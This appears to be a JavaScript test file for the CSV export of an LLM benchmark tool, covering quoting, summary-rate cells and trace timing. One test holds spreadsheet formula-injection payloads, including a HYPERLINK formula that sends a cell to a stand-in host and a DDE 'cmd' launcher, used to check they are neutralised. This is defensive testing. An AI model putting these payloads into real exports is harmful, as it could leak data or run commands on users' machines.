import { test } from "node:test";
import assert from "node:assert/strict";

import { rowsToCsv, cellsToCsv, ROW_COLUMNS, CELL_COLUMNS } from "../src/export.js";
import { summarize } from "../src/runner.js";

const row = (over = {}) => ({
  task: "health", mode: "harness", client: "openai:gpt-4o-mini", model: "gpt-4o-mini", index: 1,
  correct: true, reason: 'status "ok", matches', error: null, toolCalls: [{ name: "health" }], toolUseOk: true,
  toolUseReason: "called", schemaValid: true, latencyMs: 1234, usage: { prompt_tokens: 10, completion_tokens: 5, total_tokens: 15 },
  rounds: 2, finishReason: "stop", startedAt: "2026-09-03T00:00:00.000Z", ...over,
});

test("rowsToCsv writes one header and one line per trial, quoting as needed", () => {
  const csv = rowsToCsv({ id: "run1", rows: [row(), row({ index: 2, correct: false, reason: 'said "no",\nreally', error: null, toolUseOk: null })] });
  const lines = csv.trimEnd().split("\n");
  assert.equal(lines[0], ROW_COLUMNS.join(","));
  assert.match(lines[1], /^run1,health,harness,openai:gpt-4o-mini,gpt-4o-mini,1,true,"status ""ok"", matches",,1,true,called,true,,,1234,,,10,5,15,2,stop,2026/);
  // The embedded newline stays inside its quoted field, so the record spans two physical lines.
  assert.ok(csv.includes('"said ""no"",\nreally"'));
  assert.ok(csv.endsWith("\n"));
});

test("cellsToCsv writes the summary cells; whole-number percentages stay whole, fractions get two decimals", () => {
  const summary = summarize([row(), row({ index: 2, correct: false, latencyMs: 2000 }), row({ mode: "noHarness", toolCalls: [], toolUseOk: null, schemaValid: null })]);
  const csv = cellsToCsv("run1", summary);
  const lines = csv.trimEnd().split("\n");
  assert.equal(lines[0], CELL_COLUMNS.join(","));
  assert.equal(lines.length, 3);
  // runs, scored, errors, correct, then the rates (over the scored trials). The lines pinned
  // "runs, correct" until the cells counted their error rows apart (2026-12-23).
  assert.match(lines[1], /^run1,health,openai:gpt-4o-mini,harness,2,2,0,1,50,100,100,100,0,1617,1234,2000,,,30,,,true$/);
  // A free-form cell had no schema to be valid against: the column is blank, as the tool-use one is.
  assert.match(lines[2], /^run1,health,openai:gpt-4o-mini,noHarness,1,1,0,1,100,0,,,0,1234,1234,1234,,,15,,,$/);
  const thirds = cellsToCsv("r", summarize([row(), row({ index: 2, correct: false }), row({ index: 3, correct: false })]));
  assert.match(thirds, /,3,3,0,1,33\.33,/);
  // Two answers and two trials lost to the endpoint: the rate is of the two, and the loss is its own column.
  const lost = (index) => row({ index, correct: false, error: "c: fetch failed — is http://h reachable?", errorKind: "transport", toolCalls: [], toolUseOk: null, schemaValid: null, latencyMs: 300000, usage: null });
  const half = cellsToCsv("r", summarize([row(), row({ index: 2 }), lost(3), lost(4)])).trimEnd().split("\n")[1];
  assert.match(half, /^r,health,openai:gpt-4o-mini,harness,4,2,2,2,100,100,100,100,50,1234,1234,1234,/, "runs=4, scored=2, errors=2, correct=2, correctPct=100; latency is of the scored trials");
  // Every trial lost: the cell has counts and an error rate, and no rate or latency of answers it never gave.
  const none = cellsToCsv("r", summarize([lost(1), lost(2)])).trimEnd().split("\n")[1];
  assert.match(none, /^r,health,openai:gpt-4o-mini,harness,2,0,2,0,,,,,100,,,,,,0,/, "an outage is not a 0 % cell with a 0 ms latency");
});

test("a cell a spreadsheet would read as a formula goes out as text; a negative number stays a number; --raw leaves the bytes alone", () => {
  const run = { id: "run1", rows: [row({ reason: '=HYPERLINK("http://x/?"&A1,"click")', error: "+cmd|' /C calc'!A0", judgeReason: "@SUM(1)", toolUseReason: "-2+3", canon: "=1+1" }), row({ index: 2, canon: "-5", reason: "\tpadded" }), row({ index: 3, canon: "-3|4" }), row({ index: 4, canon: "-0.5" })] };
  const lines = rowsToCsv(run).trimEnd().split("\n");
  const cells = (line) => line.match(/("([^"]|"")*"|[^,]*)(,|$)/g).map((c) => c.replace(/,$/, ""));
  const at = (line, col) => cells(line)[ROW_COLUMNS.indexOf(col)];
  assert.equal(at(lines[1], "reason"), `"'=HYPERLINK(""http://x/?""&A1,""click"")"`, "the apostrophe goes in before the usual quoting");
  assert.equal(at(lines[1], "error"), "'+cmd|' /C calc'!A0");
  assert.equal(at(lines[1], "judgeReason"), "'@SUM(1)");
  assert.equal(at(lines[1], "toolUseReason"), "'-2+3");
  assert.equal(at(lines[1], "canon"), "'=1+1");
  assert.equal(at(lines[2], "canon"), "-5", "an answer that is a negative number is not a formula");
  assert.equal(at(lines[2], "reason"), "'\tpadded");
  assert.equal(at(lines[3], "canon"), "'-3|4", "a list that opens with a minus is text");
  assert.equal(at(lines[4], "canon"), "-0.5");
  // Numbers the bench computed are never touched: a negative latency delta would still be a number.
  assert.equal(at(rowsToCsv({ id: "r", rows: [row({ latencyMs: -7 })] }).trimEnd().split("\n")[1], "latencyMs"), "-7");
  const raw = rowsToCsv(run, { raw: true }).trimEnd().split("\n");
  assert.equal(at(raw[1], "canon"), "=1+1");
  assert.equal(at(raw[1], "error"), "+cmd|' /C calc'!A0");
  assert.equal(at(raw[1], "reason"), `"=HYPERLINK(""http://x/?""&A1,""click"")"`, "still quoted for its commas and quotes");
});

test("the trial CSV carries what a row records beyond its verdict — whose error, the treatments' readings, cost, depth, source — after the older columns", () => {
  assert.deepEqual(ROW_COLUMNS.slice(0, 9), ["run", "task", "mode", "client", "model", "index", "correct", "reason", "error"]);
  assert.equal(ROW_COLUMNS[34], "formatComplied", "the older columns keep their positions");
  assert.deepEqual(ROW_COLUMNS.slice(35), ["errorKind", "errorSource", "effort", "confidence", "abstention", "perturb", "costUsd", "reasoningChars", "depth", "source"]);
  const full = row({
    effort: { how: "high", applied: true }, confidence: { how: "asked", applied: true, value: 0.85 }, abstain: { how: "half", applied: true, unanswerable: true, abstention: "abstained" },
    perturb: { how: "typos", applied: true }, cost: { usd: 0.00012345 }, reasoningChars: 2048, ctx: { depth: 0.9 }, source: "public",
  });
  const lost = row({ index: 2, correct: false, error: "request timed out", errorKind: "timeout", errorSource: "endpoint" });
  const old = row({ index: 3, correct: false, error: "local:m: fetch failed — is http://h reachable?" }); // saved before the kind was recorded
  const lines = rowsToCsv({ id: "run1", rows: [full, lost, old, row({ index: 4 })] }).trimEnd().split("\n");
  const tail = (line) => line.split(",").slice(-10);
  assert.deepEqual(tail(lines[1]), ["", "", "high", "0.85", "abstained", "typos", "0.00012345", "2048", "0.90", "public"]);
  assert.deepEqual(tail(lines[2]).slice(0, 2), ["timeout", "endpoint"]);
  assert.deepEqual(tail(lines[3]).slice(0, 2), ["transport", ""], "an older error row's kind is read from its message");
  assert.deepEqual(tail(lines[4]), ["", "", "", "", "", "", "", "", "", ""], "a plain scored row leaves them empty");
});

test("a dialogue's trace is timed from the start of the trial, not from the start of each user turn", async () => {
  const { traceEvents } = await import("../src/export.js");
  // As the runner records it: every loop turn's ms restarts with its user turn; dialogue[].ms is each turn's length.
  const dialogueRow = {
    prompt: "restock", latencyMs: 73178, finishReason: "stop", toolCalls: [{ id: "c1", name: "list", arguments: {}, turn: 1 }, { id: "c2", name: "set", arguments: {}, turn: 2 }],
    toolResults: [{ id: "c1", name: "list", ok: true, content: "[]" }, { id: "c2", name: "set", ok: true, content: "{}" }],
    turns: [
      { round: 1, ms: 1345, text: "listing", calls: ["c1"], dialogueTurn: 1 }, { round: 2, ms: 19674, text: "first", calls: [], dialogueTurn: 1 },
      { round: 1, ms: 8239, text: "setting", calls: ["c2"], dialogueTurn: 2 }, { round: 2, ms: 17552, text: "second", calls: [], dialogueTurn: 2 },
      { round: 1, ms: 35948, text: "third", calls: [], dialogueTurn: 3 },
    ],
    dialogue: [{ turn: 1, user: "restock", answer: "first", ms: 19674 }, { turn: 2, user: "change", answer: "second", ms: 17552 }, { turn: 3, user: "report", answer: "third", ms: 35948 }],
  };
  const timed = traceEvents(dialogueRow).filter((e) => e.kind === "assistant").map((e) => [e.turn, e.round, e.ms]);
  assert.deepEqual(timed, [[1, 1, 1345], [1, 2, 19674], [2, 1, 19674 + 8239], [2, 2, 19674 + 17552], [3, 1, 19674 + 17552 + 35948]]);
  assert.ok(timed.every((t, i) => i === 0 || t[2] >= timed[i - 1][2]), "the offsets never run backwards");
  assert.ok(timed.at(-1)[2] <= dialogueRow.latencyMs, "and end within the trial");
  // A single-turn row is as it was.
  assert.deepEqual(traceEvents({ prompt: "p", turns: [{ round: 1, ms: 5, text: "a", calls: [] }] }).filter((e) => e.kind === "assistant").map((e) => e.ms), [5]);
});
